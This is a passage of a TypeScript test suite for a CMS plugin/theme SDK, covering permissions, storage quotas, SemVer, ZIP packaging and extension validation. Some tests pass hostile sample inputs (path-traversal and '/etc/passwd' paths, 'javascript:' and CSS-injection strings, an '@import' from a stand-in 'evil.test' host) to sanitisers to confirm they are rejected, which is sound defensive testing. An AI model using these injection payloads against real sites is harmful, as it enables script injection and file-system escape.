    assert.ok(VALDEVRA_SDK_TYPE_CONTRACTS.includes(token), `Missing ${token} in VALDEVRA_SDK_TYPE_CONTRACTS`);
  }

  // Settings & theme config reads
  const siteSettings = fullApiRef.settings.getSiteSettings();
  assert.ok(typeof siteSettings.siteTitle === 'string' && siteSettings.siteTitle.length > 0);
  const themeConfig = fullApiRef.settings.getThemeConfig();
  assert.ok(typeof themeConfig === 'object');

  // Auth / RBAC read APIs
  const currentRole = fullApiRef.auth.getCurrentRole();
  assert.equal(currentRole?.id, 'role-superadmin');
  assert.ok(fullApiRef.auth.getRoles().length >= 1);
  assert.ok(fullApiRef.auth.listUsers().length >= 1);

  // Versioned storage + migration + clear
  assert.equal(fullApiRef.storage.getSchemaVersion(), 1);
  await fullApiRef.storage.set('legacyKey', 'hello');
  assert.equal(await fullApiRef.storage.get('legacyKey'), 'hello');

  const migrated = await fullApiRef.storage.migrate(
    2,
    (data: Record<string, unknown>, prevVersion: number) => ({
      ...data,
      migratedFrom: prevVersion,
      v2Key: `${String(data.legacyKey ?? '')}-v2`,
    })
  );
  assert.equal(migrated.v2Key, 'hello-v2');
  assert.equal(migrated.migratedFrom, 1);
  assert.equal(fullApiRef.storage.getSchemaVersion(), 2);
  assert.equal(await fullApiRef.storage.get('v2Key'), 'hello-v2');

  await fullApiRef.storage.clear();
  assert.equal((await fullApiRef.storage.keys()).length, 0);

  // Permission enforcement on restricted plugin
  assert.throws(() => restrictedApiRef.auth.getRoles(), /PERMISSION_DENIED|auth:read/);
  assert.throws(() => restrictedApiRef.auth.listUsers(), /PERMISSION_DENIED|auth:read/);
  await assert.rejects(() => restrictedApiRef.content.delete('nonexistent'), /PERMISSION_DENIED|content:write/);
  await assert.rejects(() => restrictedApiRef.storage.clear(), /PERMISSION_DENIED|storage:write/);
});

test('Extended Pro SDK exposes content.count/getBySlug, auth.requirePermission, i18n, runtime introspection, 2 MB storage quota guard, and SemVer checks', async () => {
  // SemVer compatibility matrix against host 1.0.0
  assert.equal(isSemVerCompatible('1.0.0', '1.0.0'), true);
  assert.equal(isSemVerCompatible('1.0.4', '1.0.0'), true);
  assert.equal(isSemVerCompatible('1.1.0', '1.0.0'), false);
  assert.equal(isSemVerCompatible('2.0.0', '1.0.0'), false);
  assert.equal(isSemVerCompatible('not-a-semver', '1.0.0'), false);
  assert.equal(isSemVerCompatible('1.2.9', '1.3.0'), true);

  const seed = createSeedState();
  seed.activeThemeId = 'valdevra-editorial-pro';
  const adapter = new MemoryDataAdapter(seed);
  const kernel = new ValdevraKernel({ adapter, disableBroadcast: true });
  kernel.registerTheme(valdevraEditorialProTheme);

  let apiRef!: ValdevraPluginAPI;
  const inspectorPlugin = defineValdevraPlugin({
    manifest: {
      id: 'sdk-runtime-inspector',
      name: 'SDK Runtime Inspector',
      version: '1.0.0',
      author: 'QA',
      description: 'Exercises count, getBySlug, i18n, runtime, requirePermission, and storage quota.',
      permissions: ['content:read', 'storage:read', 'storage:write', 'auth:read'],
    },
    onActivate(api) {
      apiRef = api;
    },
  });

  kernel.registerPlugin(inspectorPlugin);
  await kernel.boot();
  await kernel.activatePlugin('sdk-runtime-inspector');

  // content.count & content.getBySlug
  const posts = await apiRef.content.query('post');
  assert.ok(posts.length > 0);
  const totalPosts = await apiRef.content.count('post');
  assert.equal(totalPosts, posts.length);
  const firstPost = posts[0];
  assert.ok(firstPost, 'Expected at least one seeded post');
  const bySlug = await apiRef.content.getBySlug('post', firstPost.slug);
  assert.equal(bySlug?.id, firstPost.id);
  const missing = await apiRef.content.getBySlug('post', 'definitely-missing-slug-xyz');
  assert.equal(missing, null);

  // i18n namespace
  assert.equal(apiRef.i18n.getDefaultLocale(), 'en');
  assert.deepEqual(apiRef.i18n.getSupportedLocales(), SUPPORTED_LOCALES);
  const localized = apiRef.i18n.getLocalizedContent(firstPost, 'en');
  assert.equal(localized.title, firstPost.title);

  // runtime introspection namespace
  assert.equal(apiRef.runtime.getActiveThemeId(), 'valdevra-editorial-pro');
  assert.equal(apiRef.runtime.isPluginActive('sdk-runtime-inspector'), true);
  assert.equal(apiRef.runtime.isPluginActive('non-existent-plugin'), false);
  assert.ok(apiRef.runtime.listActivePluginIds().includes('sdk-runtime-inspector'));
  assert.equal(apiRef.runtime.isApiCompatible('1.0.0'), true);
  assert.equal(apiRef.runtime.isApiCompatible('1.0.4'), true);
  assert.equal(apiRef.runtime.isApiCompatible('1.1.0'), false);
  assert.equal(apiRef.runtime.isApiCompatible('2.0.0'), false);

  // auth.requirePermission passes for superadmin
  assert.doesNotThrow(() => apiRef.auth.requirePermission('content:read'));

  // Switch to a restricted role kernel to verify auth.requirePermission throws FORBIDDEN
  const restrictedSeed = createSeedState();
  restrictedSeed.roles.push({
    id: 'role-readonly-qa',
    name: 'Read Only QA',
    description: 'Minimal role for RBAC test',
    permissions: ['content:read'],
  });
  restrictedSeed.users.push({
    id: 'user-readonly-qa',
    name: 'Read Only QA',
    email: 'readonly@example.com',
    roleId: 'role-readonly-qa',
    status: 'active',
    createdAt: new Date().toISOString(),
  });
  restrictedSeed.activeUserId = 'user-readonly-qa';
  const restrictedKernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(restrictedSeed),
    disableBroadcast: true,
  });
  let restrictedApi!: ValdevraPluginAPI;
  restrictedKernel.registerTheme(valdevraEditorialProTheme);
  restrictedKernel.registerPlugin(
    defineValdevraPlugin({
      manifest: {
        id: 'rbac-probe',
        name: 'RBAC Probe',
        version: '1.0.0',
        author: 'QA',
        description: 'Checks auth.requirePermission failure.',
        permissions: ['auth:read'],
      },
      onActivate(api) {
        restrictedApi = api;
      },
    })
  );
  await restrictedKernel.boot();
  await restrictedKernel.activatePlugin('rbac-probe');
  assert.doesNotThrow(() => restrictedApi.auth.requirePermission('content:read'));
  assert.throws(
    () => restrictedApi.auth.requirePermission('settings:write'),
    (err: unknown) => err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.FORBIDDEN
  );

  // 2 MB isolated storage quota guard
  assert.equal(apiRef.storage.maxBytes, PLUGIN_STORAGE_MAX_BYTES);
  const oversizedPayload = 'x'.repeat(PLUGIN_STORAGE_MAX_BYTES + 4096);
  await assert.rejects(
    () => apiRef.storage.set('too-big', oversizedPayload),
    (err: unknown) =>
      err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.STORAGE_QUOTA_EXCEEDED
  );
  await assert.rejects(
    () => apiRef.storage.migrate(2, () => ({ huge: oversizedPayload })),
    (err: unknown) =>
      err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.STORAGE_QUOTA_EXCEEDED
  );
});

test('validateExtensionFolderFiles verifies compliant and non-compliant external folders and focused Markdown guide builders generate complete specs', () => {
  // Compliant plugin folder with assets/ and locales/
  const starterPlugin = generateStarterPluginFiles({
    id: 'acme-compliant-plugin',
    name: 'Acme Compliant Plugin',
    author: 'QA Studio',
    includeSettings: true,
    includeSlot: true,
    includeAssets: true,
    includeLocales: true,
    includeReadme: true,
  });
  assert.ok(starterPlugin.some((f) => f.path === 'src/plugins/acme-compliant-plugin/locales/en.json'));
  const pluginReport = validateExtensionFolderFiles(
    'plugin',
    starterPlugin.map((f) => ({ relativePath: f.path, content: f.content })),
    { hostApiVersion: API_VERSION }
  );
  assert.equal(pluginReport.valid, true, `Unexpected plugin errors: ${pluginReport.errors.join('; ')}`);
  assert.equal(pluginReport.isolatedFromCore, true);
  assert.equal(pluginReport.isolatedFromSiblings, true);
  assert.equal(pluginReport.hasDefaultExport, true);
  assert.equal(pluginReport.folderIdMatchesManifest, true);
  assert.equal(pluginReport.semverValid, true);
  assert.equal(pluginReport.apiCompatible, true);
  assert.equal(pluginReport.hasLocalesDir, true);
  assert.equal(pluginReport.hasAssetsDir, true);
  assert.ok(pluginReport.presentOptionalEntries.includes('locales'));
  assert.ok(pluginReport.presentOptionalEntries.includes('assets'));

  // Compliant theme folder with assets/ and locales/
  const starterTheme = generateStarterThemeFiles({
    id: 'acme-compliant-theme',
    name: 'Acme Compliant Theme',
    author: 'QA Studio',
    includePartials: true,
    includeAssets: true,
    includeLocales: true,
    includeReadme: true,
  });
  assert.ok(starterTheme.some((f) => f.path === 'src/themes/acme-compliant-theme/locales/en.json'));
  const themeReport = validateExtensionFolderFiles(
    'theme',
    starterTheme.map((f) => ({ relativePath: f.path, content: f.content })),
    { hostApiVersion: API_VERSION }
  );
  assert.equal(themeReport.valid, true, `Unexpected theme errors: ${themeReport.errors.join('; ')}`);
  assert.equal(themeReport.isolatedFromCore, true);
  assert.equal(themeReport.isolatedFromSiblings, true);
  assert.equal(themeReport.hasDefaultExport, true);
  assert.equal(themeReport.folderIdMatchesManifest, true);
  assert.equal(themeReport.hasLocalesDir, true);
  assert.equal(themeReport.hasAssetsDir, true);

  // Violation plugin folder catches all 6 rule breaches
  const badReport = validateExtensionFolderFiles(
    'plugin',
    [
      {
        relativePath: 'src/plugins/bad-external-plugin/manifest.ts',
        content: `import { definePluginManifest } from '@cmsvaldevra/sdk';
export const badManifest = definePluginManifest({
  id: 'wrong-id-name',
  name: 'Bad External',
  version: 'v1.0',
  apiVersion: '2.0.0',
  author: 'QA',
  description: 'Broken extension.',
  permissions: [],
});`,
      },
      {
        relativePath: 'src/plugins/bad-external-plugin/index.tsx',
        content: `import { ValdevraKernel } from '@/src/core/kernel';
import { valdevraSeoProPlugin } from '@/src/plugins/valdevra-seo-pro';
export const badPlugin = { ValdevraKernel, valdevraSeoProPlugin };`,
      },
    ],
    { hostApiVersion: API_VERSION }
  );
  assert.equal(badReport.valid, false);
  assert.equal(badReport.isolatedFromCore, false);
  assert.equal(badReport.isolatedFromSiblings, false);
  assert.equal(badReport.hasDefaultExport, false);
  assert.equal(badReport.folderIdMatchesManifest, false);
  assert.equal(badReport.semverValid, false);
  assert.equal(badReport.apiCompatible, false);
  assert.ok(badReport.errors.length >= 6);

  // Focused Markdown guide builders
  const folderSpec = buildFolderStructureSpecMarkdown();
  assert.ok(folderSpec.includes('src/plugins/'));
  assert.ok(folderSpec.includes('src/themes/'));

  const pluginGuide = buildPluginIntegrationGuideMarkdown();
  assert.ok(pluginGuide.includes(`ValdevraPluginAPI Reference (${STANDARD_PLUGIN_API_DOCS.length} Endpoints)`));
  assert.ok(pluginGuide.includes('STORAGE_QUOTA_EXCEEDED'));

  const themeGuide = buildThemeIntegrationGuideMarkdown();
  assert.ok(themeGuide.includes('Mandatory Frontend UI Slot Zones'));
  assert.ok(themeGuide.includes('ThemeBlockRenderer'));

  const pluginPrompt = buildExternalBuilderPromptMarkdown('plugin', {
    id: 'acme-webhooks',
    name: 'Acme Webhooks',
    permissions: ['hooks:read', 'settings:read'],
  });
  assert.ok(pluginPrompt.includes('src/plugins/acme-webhooks/'));
  assert.ok(pluginPrompt.includes('hooks:read, settings:read'));

  const themePrompt = buildExternalBuilderPromptMarkdown('theme', {
    id: 'acme-editorial',
    name: 'Acme Editorial',
    darkMode: true,
  });
  assert.ok(themePrompt.includes('src/themes/acme-editorial/'));
  assert.ok(themePrompt.includes('**Dark Mode Default**: true'));
});

test('ZIP archive module round-trips canonical starter kits and enforces zip-slip & size caps', async () => {
  // Path sanitization rejects traversal, absolute, backslash, drive, and control characters
  assert.equal(sanitizeArchiveEntryPath('src/plugins/acme/index.tsx'), 'src/plugins/acme/index.tsx');
  assert.equal(sanitizeArchiveEntryPath('src/plugins/acme/'), 'src/plugins/acme');
  assert.equal(sanitizeArchiveEntryPath('../evil.ts'), null);
  assert.equal(sanitizeArchiveEntryPath('src/../../evil.ts'), null);
  assert.equal(sanitizeArchiveEntryPath('/etc/passwd'), null);
  assert.equal(sanitizeArchiveEntryPath('a\\b.ts'), null);
  assert.equal(sanitizeArchiveEntryPath('C:foo.ts'), null);
  assert.equal(sanitizeArchiveEntryPath('a/\0b.ts'), null);
  assert.equal(sanitizeArchiveEntryPath(''), null);

  // Encoder rejects unsafe entry path immediately
  assert.throws(() => createZipArchive([{ path: '../escape.json', content: '{}' }]));

  // Round-trip a full starter plugin kit including package.valdevra.json & valdevra-sdk.d.ts
  const starterFiles = generateStarterPluginFiles({
    id: 'acme-zip-kit',
    name: 'Acme Zip Kit',
    author: 'QA Studio',
    includeSettings: true,
    includeSlot: true,
    includeAssets: true,
    includeLocales: true,
    includeReadme: true,
  });
  const starterPkg = createStarterExternalPluginPackage({
    id: 'acme-zip-kit',
    name: 'Acme Zip Kit',
    author: 'QA Studio',
    rich: true,
  });
  const archiveBytes = createZipArchive([
    ...starterFiles.map((f) => ({ path: f.path, content: f.content })),
    { path: 'src/plugins/acme-zip-kit/package.valdevra.json', content: JSON.stringify(starterPkg, null, 2) },
    { path: 'src/plugins/acme-zip-kit/valdevra-sdk.d.ts', content: VALDEVRA_SDK_TYPE_CONTRACTS },
  ]);

  const extracted = await extractZipArchive(archiveBytes);
  assert.equal(extracted.length, starterFiles.length + 2);
  const pkgEntry = extracted.find((f) => f.relativePath.endsWith('/package.valdevra.json'));
  assert.ok(pkgEntry);
  assert.equal(JSON.parse(pkgEntry.content).manifest.id, 'acme-zip-kit');

  const folderReport = validateExtensionFolderFiles(
    'plugin',
    extracted.map((f) => ({ relativePath: f.relativePath, content: f.content })),
    { hostApiVersion: API_VERSION }
  );
  assert.equal(folderReport.valid, true, `Unexpected ZIP folder errors: ${folderReport.errors.join('; ')}`);

  // Corrupted / truncated bytes fail cleanly
  await assert.rejects(() => extractZipArchive(new Uint8Array([0x50, 0x4b, 0x03, 0x04])));

  // Limit enforcement: maxFiles, maxFileBytes, maxTotalBytes
  await assert.rejects(() => extractZipArchive(archiveBytes, { maxFiles: 2 }));
  await assert.rejects(() => extractZipArchive(archiveBytes, { maxFileBytes: 64 }));
  await assert.rejects(() => extractZipArchive(archiveBytes, { maxTotalBytes: 256 }));
});

test('v1.1 external package SDK enforces strict SemVer, CSS/URL sanitization, permissions, core locks, and in-place upgrades', async () => {
  // Safe CSS token guard
  assert.equal(isSafeCssValue('#0F172A'), true);
  assert.equal(isSafeCssValue('var(--font-newsreader), Georgia, serif'), true);
  assert.equal(isSafeCssValue('red; position: fixed'), false);
  assert.equal(isSafeCssValue('url(javascript:alert(1))'), false);
  assert.equal(isSafeCssValue('url(data:text/html,<script>)'), false);
  assert.equal(isSafeCssValue('expression(alert(1))'), false);
  assert.equal(isSafeCssValue('@import "https://evil.test/x.css"'), false);

  // Rich v1.1 plugin package installs, activates, and wires all extended capabilities
  const richPluginPkg = createStarterExternalPluginPackage({
    id: 'acme-rich',
    name: 'Acme Rich Spotlight',
    author: 'QA Studio',
    version: '1.0.0',
    rich: true,
  });
  const parsedRich = parseExternalExtensionPackage(richPluginPkg);
  assert.equal(parsedRich.valid, true, `Unexpected rich plugin errors: ${parsedRich.valid ? '' : parsedRich.errors.join('; ')}`);

  // Reject incompatible future minor API version (strict SemVer, not major-only)
  const badApiPkg = structuredClone(richPluginPkg);
  badApiPkg.manifest.apiVersion = '1.99.0';
  assert.equal(parseExternalExtensionPackage(badApiPkg).valid, false);

  // Reject forged isCoreModule flag
  const forgedCorePkg = structuredClone(richPluginPkg);
  (forgedCorePkg.manifest as unknown as Record<string, unknown>).isCoreModule = true;
  assert.equal(parseExternalExtensionPackage(forgedCorePkg).valid, false);

  // Reject missing permissions for publicPage / block / contentType
  const missingPermPkg = structuredClone(richPluginPkg);
  missingPermPkg.manifest.permissions = missingPermPkg.manifest.permissions.filter(
    (p) => p !== 'routes:public' && p !== 'editor:blocks' && p !== 'content:schema'
  );
  const missingPermRes = parseExternalExtensionPackage(missingPermPkg);
  assert.equal(missingPermRes.valid, false);
  if (!missingPermRes.valid) {
    assert.ok(missingPermRes.errors.some((e) => e.includes('routes:public')));
    assert.ok(missingPermRes.errors.some((e) => e.includes('editor:blocks')));
    assert.ok(missingPermRes.errors.some((e) => e.includes('content:schema')));
  }

  // Reject unsafe javascript: CTA URL in slot
  const badHrefPkg = structuredClone(richPluginPkg);
  badHrefPkg.features!.slots![0]!.ctaHref = 'javascript:alert(1)';
  assert.equal(parseExternalExtensionPackage(badHrefPkg).valid, false);

  // Rich v1.1 theme package complies with 6-slot standard and blocks CSS injection
  const richThemePkg = createStarterExternalThemePackage({
    id: 'acme-magazine-pro',
    name: 'Acme Magazine Pro',
    author: 'QA Studio',
    variant: 'magazine',
  });
  assert.equal(parseExternalExtensionPackage(richThemePkg).valid, true);
  const builtTheme = buildValdevraThemeFromPackage(richThemePkg);
  assert.equal(checkThemeCompliance(builtTheme).valid, true);

  const badCssThemeA = structuredClone(richThemePkg);
  badCssThemeA.tokens.colors.accent = 'red; position: fixed';
  assert.equal(parseExternalExtensionPackage(badCssThemeA).valid, false);

  const badCssThemeB = structuredClone(richThemePkg);
  badCssThemeB.tokens.colors.background = 'url(javascript:alert(1))';
  assert.equal(parseExternalExtensionPackage(badCssThemeB).valid, false);

  // Boot kernel, register a protected core module, then verify import, upgrade, export & core protection
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  kernel.registerPlugin(
    defineValdevraPlugin({
      manifest: definePluginManifest({
        id: 'valdevra-core-content',
        name: 'Core Content',
        version: '1.0.0',
        apiVersion: API_VERSION,
        author: 'ValdevraCMS Pro',
        description: 'Protected core module stub for unit testing.',
        permissions: [],
        isCoreModule: true,
      }),
    })
  );
  await kernel.boot();

  // Overwriting protected core plugin & core theme must fail
  const overwriteCorePlugin = createStarterExternalPluginPackage({
    id: 'valdevra-core-content',
    name: 'Spoofed Core',
  });
  const corePluginRes = await kernel.importExternalPackage(overwriteCorePlugin, { autoActivate: true });
  assert.equal(corePluginRes.ok, false);

  const overwriteCoreTheme = createStarterExternalThemePackage({
    id: 'valdevra-core-theme',
    name: 'Spoofed Core Theme',
  });
  const coreThemeRes = await kernel.importExternalPackage(overwriteCoreTheme, { autoActivate: true });
  assert.equal(coreThemeRes.ok, false);

  // Install & activate rich v1.1 plugin
  const installRes = await kernel.importExternalPackage(richPluginPkg, {
    autoAddToAccount: true,
    autoActivate: true,
  });
  assert.equal(installRes.ok, true);
  if (installRes.ok) {
    assert.equal(installRes.id, 'acme-rich');
    assert.equal(installRes.version, '1.0.0');
    assert.equal(installRes.upgradedFrom, undefined);
  }

  const snap = kernel.getSnapshot();
  assert.ok(snap.enabledPlugins.includes('acme-rich'));
  assert.equal(
    kernel.getSlotsByName('frontend.afterContent').filter((s) => s.pluginId === 'acme-rich').length,
    1
  );
  assert.equal(
    kernel.getSlotsByName('admin.dashboard.widgets').filter((s) => s.pluginId === 'acme-rich').length,
    1
  );
  assert.ok(snap.publicRoutes.some((r) => r.path === '/acme-rich' && r.registeredBy === 'acme-rich'));
  assert.ok(snap.blocks.some((b) => b.type === 'acme-rich-callout' && b.registeredBy === 'acme-rich'));
  assert.ok(snap.contentTypes.some((c) => c.id === 'acme-rich-item'));
  assert.ok(kernel.listRegisteredServices().some((s) => s.key === 'acme-rich:service'));

  // Persist user settings including select field `tone`
  await kernel.updatePluginSettings('acme-rich', {
    enabled: true,
    headline: 'Custom Preserved Headline',
    tone: 'success',
  });

  // In-place upgrade 1.0.0 -> 1.2.0 keeps plugin active, preserves settings, and avoids duplicate slots
  const upgradedPkg = createStarterExternalPluginPackage({
    id: 'acme-rich',
    name: 'Acme Rich Spotlight',
    author: 'QA Studio',
    version: '1.2.0',
    rich: true,
  });
  const upgradeRes = await kernel.importExternalPackage(upgradedPkg, { autoAddToAccount: true });
  assert.equal(upgradeRes.ok, true);
  if (upgradeRes.ok) {
    assert.equal(upgradeRes.version, '1.2.0');
    assert.equal(upgradeRes.upgradedFrom, '1.0.0');
  }

  assert.ok(kernel.getSnapshot().enabledPlugins.includes('acme-rich'));
  assert.equal(
    kernel.getSlotsByName('frontend.afterContent').filter((s) => s.pluginId === 'acme-rich').length,
    1
  );
  const savedSettings = kernel.getPluginSettingsValues('acme-rich');
  assert.equal(savedSettings.headline, 'Custom Preserved Headline');
  assert.equal(savedSettings.tone, 'success');

  const exported = kernel.exportExternalPackage('plugin', 'acme-rich');
  assert.ok(exported);
  assert.equal(exported.manifest.version, '1.2.0');
});

test('Pro SDK runtime provides scoped TTL cache, isolated event bus, disposables, content publish/batch/revisions, storage usage, translator, and hardened validators', async () => {
  // Hardened validateExternalPlugin rejects future minor apiVersion and forged isCoreModule
  const badApiPlugin = defineValdevraPlugin({
    manifest: {
      id: 'bad-minor-plugin',
      name: 'Bad Minor Plugin',
      version: '1.0.0',
      apiVersion: '1.9.0',
      author: 'QA',
      description: 'Incompatible minor version.',
      permissions: [],
    },
  });
  assert.equal(validateExternalPlugin(badApiPlugin).valid, false);

  const forgedCore = defineValdevraPlugin({
    manifest: {
      id: 'forged-core',
      name: 'Forged Core',
      version: '1.0.0',
      author: 'QA',
      description: 'Claims to be core.',
      permissions: [],
      isCoreModule: true,
    },
  });
  assert.equal(validateExternalPlugin(forgedCore).valid, false);
  assert.equal(validateExternalPlugin(forgedCore, { allowCoreModule: true }).valid, true);

  // Hardened validateExternalTheme rejects CSS injection tokens and future minor apiVersion
  const injectedTheme = {
    ...valdevraEditorialProTheme,
    tokens: {
      ...valdevraEditorialProTheme.tokens,
      colors: {
        ...valdevraEditorialProTheme.tokens.colors,
        accent: '#000; background-image: url(javascript:alert(1))',
      },
    },
  };
  assert.equal(validateExternalTheme(injectedTheme).valid, false);
  const badMinorTheme = {
    ...valdevraEditorialProTheme,
    manifest: { ...valdevraEditorialProTheme.manifest, apiVersion: '1.4.0' },
  };
  assert.equal(validateExternalTheme(badMinorTheme).valid, false);

  // Live kernel integration for all new Pro ValdevraPluginAPI capabilities
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });

  let capturedApi: ValdevraPluginAPI | null = null;
  let customDisposed = false;
  const receivedEvents: string[] = [];
  let translatedFr = '';

  const PingEvent = defineTypedHook<{ msg: string }>('acme:ping');
  const MathService = defineTypedService<{ double: (n: number) => number }>('acme:math');

  const proPlugin = defineValdevraPlugin({
    manifest: {
      id: 'acme-pro-runtime',
      name: 'Acme Pro Runtime',
      version: '1.0.0',
      author: 'QA Studio',
      description: 'Exercises cache, events, disposables, content publish, storage usage, and translator.',
      permissions: [
        'content:read',
        'content:write',
        'hooks:read',
        'hooks:write',
        'storage:read',
        'storage:write',
        'services:register',
        'services:consume',
      ],
    },
    locales: {
      en: { hello: 'Hello, {{name}}!' },
      fr: { hello: 'Bonjour, {{name}}!' },
    },
    services: () => ({
      [MathService.key]: { double: (n: number) => n * 2 },
    }),
    onActivate: (api, ctx) => {
      capturedApi = api;
      translatedFr = ctx.t('hello', { name: 'Elena' }, 'fr');
      api.events.on<{ msg: string }>(PingEvent.name, (p) => {
        receivedEvents.push(`on:${p.msg}`);
      });
      api.events.once<{ msg: string }>(PingEvent.name, (p) => {
        receivedEvents.push(`once:${p.msg}`);
      });
      api.disposables.add(() => {
        customDisposed = true;
      }, 'custom-timer');
    },
  });

  kernel.registerPlugin(proPlugin);
  await kernel.boot();
  await kernel.activatePlugin('acme-pro-runtime');

  assert.ok(capturedApi);
  const api = capturedApi as ValdevraPluginAPI;
  assert.equal(translatedFr, 'Bonjour, Elena!');

  // Typed services discovery
  assert.equal(api.services.has(MathService.key), true);
  assert.ok(api.services.listKeys().includes(MathService.key));
  assert.equal(api.services.get<{ double: (n: number) => number }>(MathService.key)?.double(21), 42);

  // Scoped TTL cache + stats + getOrSet deduplication
  let computed = 0;
  const v1 = await api.cache.getOrSet('k1', () => {
    computed += 1;
    return 'cached-value';
  }, 60_000);
  const v2 = await api.cache.getOrSet('k1', () => {
    computed += 1;
    return 'never-used';
  }, 60_000);
  assert.equal(v1, 'cached-value');
  assert.equal(v2, 'cached-value');
  assert.equal(computed, 1);
  assert.equal(api.cache.stats().hits, 1);
  assert.equal(api.cache.stats().misses, 1);
  assert.equal(api.cache.stats().size, 1);

  // Cross-plugin isolated events (on + once)
  await api.events.emit(PingEvent.name, { msg: 'first' });
  await api.events.emit(PingEvent.name, { msg: 'second' });
  assert.deepEqual(receivedEvents, ['on:first', 'once:first', 'on:second']);

  // Content batchSave, publish, unpublish & listRevisions
  const batch = await api.content.batchSave([
    { typeId: 'post', title: 'Batch One', slug: '/batch-one', status: 'draft' },
    { typeId: 'post', title: 'Batch Two', slug: '/batch-two', status: 'draft' },
  ]);
  assert.equal(batch.length, 2);
  const published = await api.content.publish(batch[0]!.id);
  assert.equal(published.status, 'published');
  const unpublished = await api.content.unpublish(batch[0]!.id);
  assert.equal(unpublished.status, 'draft');
  const revisions = await api.content.listRevisions(batch[0]!.id);
  assert.ok(revisions.length >= 1);

  // Storage usageBytes & getAll
  assert.equal(api.storage.getUsageBytes(), 0);
  await api.storage.set('alpha', { count: 7 }, 1);
  assert.ok(api.storage.getUsageBytes() > 10);
  assert.deepEqual(await api.storage.getAll(), { alpha: { count: 7 } });

  // Security & i18n helpers
  assert.equal(api.security.escapeHtml('<script>"x"&\'y\'</script>'), '&lt;script&gt;&quot;x&quot;&amp;&#39;y&#39;&lt;/script&gt;');
  assert.equal(escapeHtml('a < b'), 'a &lt; b');
  assert.equal(api.security.isSafeCssValue('#0F172A'), true);
  assert.equal(api.security.isSafeCssValue('red; position:fixed'), false);
  const t = api.i18n.createTranslator({ en: { items: '{{count}} item(s)' } });
  assert.equal(t('items', { count: 3 }, 'de'), '3 item(s)');

  // Deactivation automatically disposes custom disposables, event listeners, AND clears scoped cache
  await kernel.deactivatePlugin('acme-pro-runtime');
  assert.equal(customDisposed, true);
  assert.equal(api.cache.stats().size, 0);
  await kernel.eventBus.emit(PingEvent.name, { msg: 'after-deactivate' });
  assert.deepEqual(receivedEvents, ['on:first', 'once:first', 'on:second']);
});

test('Zero-core testing harness (createMockPluginAPI / testValdevraPlugin) and Draft-2020-12 JSON Schemas work standalone', async () => {
  // Permission enforcement inside createMockPluginAPI
  const locked = createMockPluginAPI({ pluginId: 'locked-plugin', permissions: [] });
  await assert.rejects(
    () => locked.api.content.query('post'),
    (err: unknown) => err instanceof ValdevraPermissionError && err.requiredPermission === 'content:read'
  );
  await assert.rejects(
    () => locked.api.storage.set('k', 'v'),
    (err: unknown) => err instanceof ValdevraPermissionError && err.requiredPermission === 'storage:write'
  );

  // Quota enforcement inside createMockPluginAPI
  const tinyQuota = createMockPluginAPI({
    pluginId: 'tiny-quota',
    permissions: ['storage:read', 'storage:write'],
    storageMaxBytes: 64,
  });
  await assert.rejects(
    () => tinyQuota.api.storage.set('blob', 'x'.repeat(200)),
    (err: unknown) => err instanceof ValdevraError && err.code === VALDEVRA_ERROR_CODES.STORAGE_QUOTA_EXCEEDED
  );

  // Full lifecycle test with testValdevraPlugin
  const lifecycle: string[] = [];
  const samplePlugin = defineValdevraPlugin({
    manifest: {
      id: 'standalone-test-plugin',
      name: 'Standalone Test Plugin',
      version: '1.2.0',
      author: 'External Dev',
      description: 'Tested strictly via @cmsvaldevra/sdk.',
      permissions: ['storage:read', 'storage:write', 'services:register', 'hooks:read'],
    },
    onInstall: async (api) => {
      lifecycle.push('install');
      await api.storage.set('v', 1, 1);
    },
    onActivate: (api) => {
      lifecycle.push('activate');
      api.services.register('standalone:ping', () => 'pong');
      api.disposables.add(() => lifecycle.push('dispose-custom'));
    },
    onUpdate: async (api, prev) => {
      lifecycle.push(`update:${prev}`);
      await api.storage.migrate(2, (d) => ({ ...d, from: prev }));
    },
    onDeactivate: () => {
      lifecycle.push('deactivate');
    },
    onUninstall: async (api) => {
      lifecycle.push('uninstall');
      await api.storage.clear();
    },
  });

  const session = await testValdevraPlugin(samplePlugin, { runInstall: true });
  assert.equal(session.validation.valid, true);
  assert.equal(session.state.services.has('standalone:ping'), true);
  await session.runUpdate('1.1.0');
  assert.equal(session.api.storage.getSchemaVersion(), 2);
  const disposedCount = await session.deactivate();
  assert.equal(disposedCount, 2);
  assert.equal(session.state.services.size, 0);
  await session.uninstall();
  assert.deepEqual(await session.api.storage.keys(), []);
  assert.deepEqual(lifecycle, ['install', 'activate', 'update:1.1.0', 'deactivate', 'dispose-custom', 'uninstall']);

  // Draft-2020-12 JSON Schemas + $schema compatibility with parseExternalExtensionPackage
  const pluginSchema = buildExternalPluginPackageJsonSchema();
  assert.equal(pluginSchema.$schema, 'https://json-schema.org/draft/2020-12/schema');
  assert.ok(JSON.stringify(pluginSchema).includes('valdevra-external-plugin'));
  assert.ok(JSON.stringify(pluginSchema).includes('publicPage'));

  const themeSchema = buildExternalThemePackageJsonSchema();
  assert.equal(themeSchema.$schema, 'https://json-schema.org/draft/2020-12/schema');
  assert.ok(JSON.stringify(themeSchema).includes('valdevra-external-theme'));
  assert.ok(JSON.stringify(themeSchema).includes('customizerDefaults'));

  const starterWithSchema = {
    $schema: './package.schema.json',
    ...createStarterExternalPluginPackage({ id: 'schema-aware', name: 'Schema Aware', rich: true }),
  };
  assert.equal(parseExternalExtensionPackage(starterWithSchema).valid, true);
});

test('Pro SDK v2 runtime provides scoped auto-disposed scheduler, typed tokens, settings.watch, pagination, duplicate, restoreRevision, and slugify', async () => {
  // Pure slugify Unicode normalization
  assert.equal(slugify('Café Architecture Guide 2026!'), 'cafe-architecture-guide-2026');
  assert.equal(slugify('  Über & Résumé  ', { leadingSlash: true }), '/uber-resume');
  assert.equal(slugify('!!!'), 'untitled');

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  await kernel.boot();

  const SlugToken = defineTypedService<{ make: (s: string) => string }>('pro-v2:slugger');
  const MissingToken = defineTypedService<{ noop: () => void }>('pro-v2:missing');
  const PingToken = defineTypedHook<{ seq: number }>('pro-v2:ping');

  let capturedApi: ValdevraPluginAPI | null = null;
  let timerFired = false;
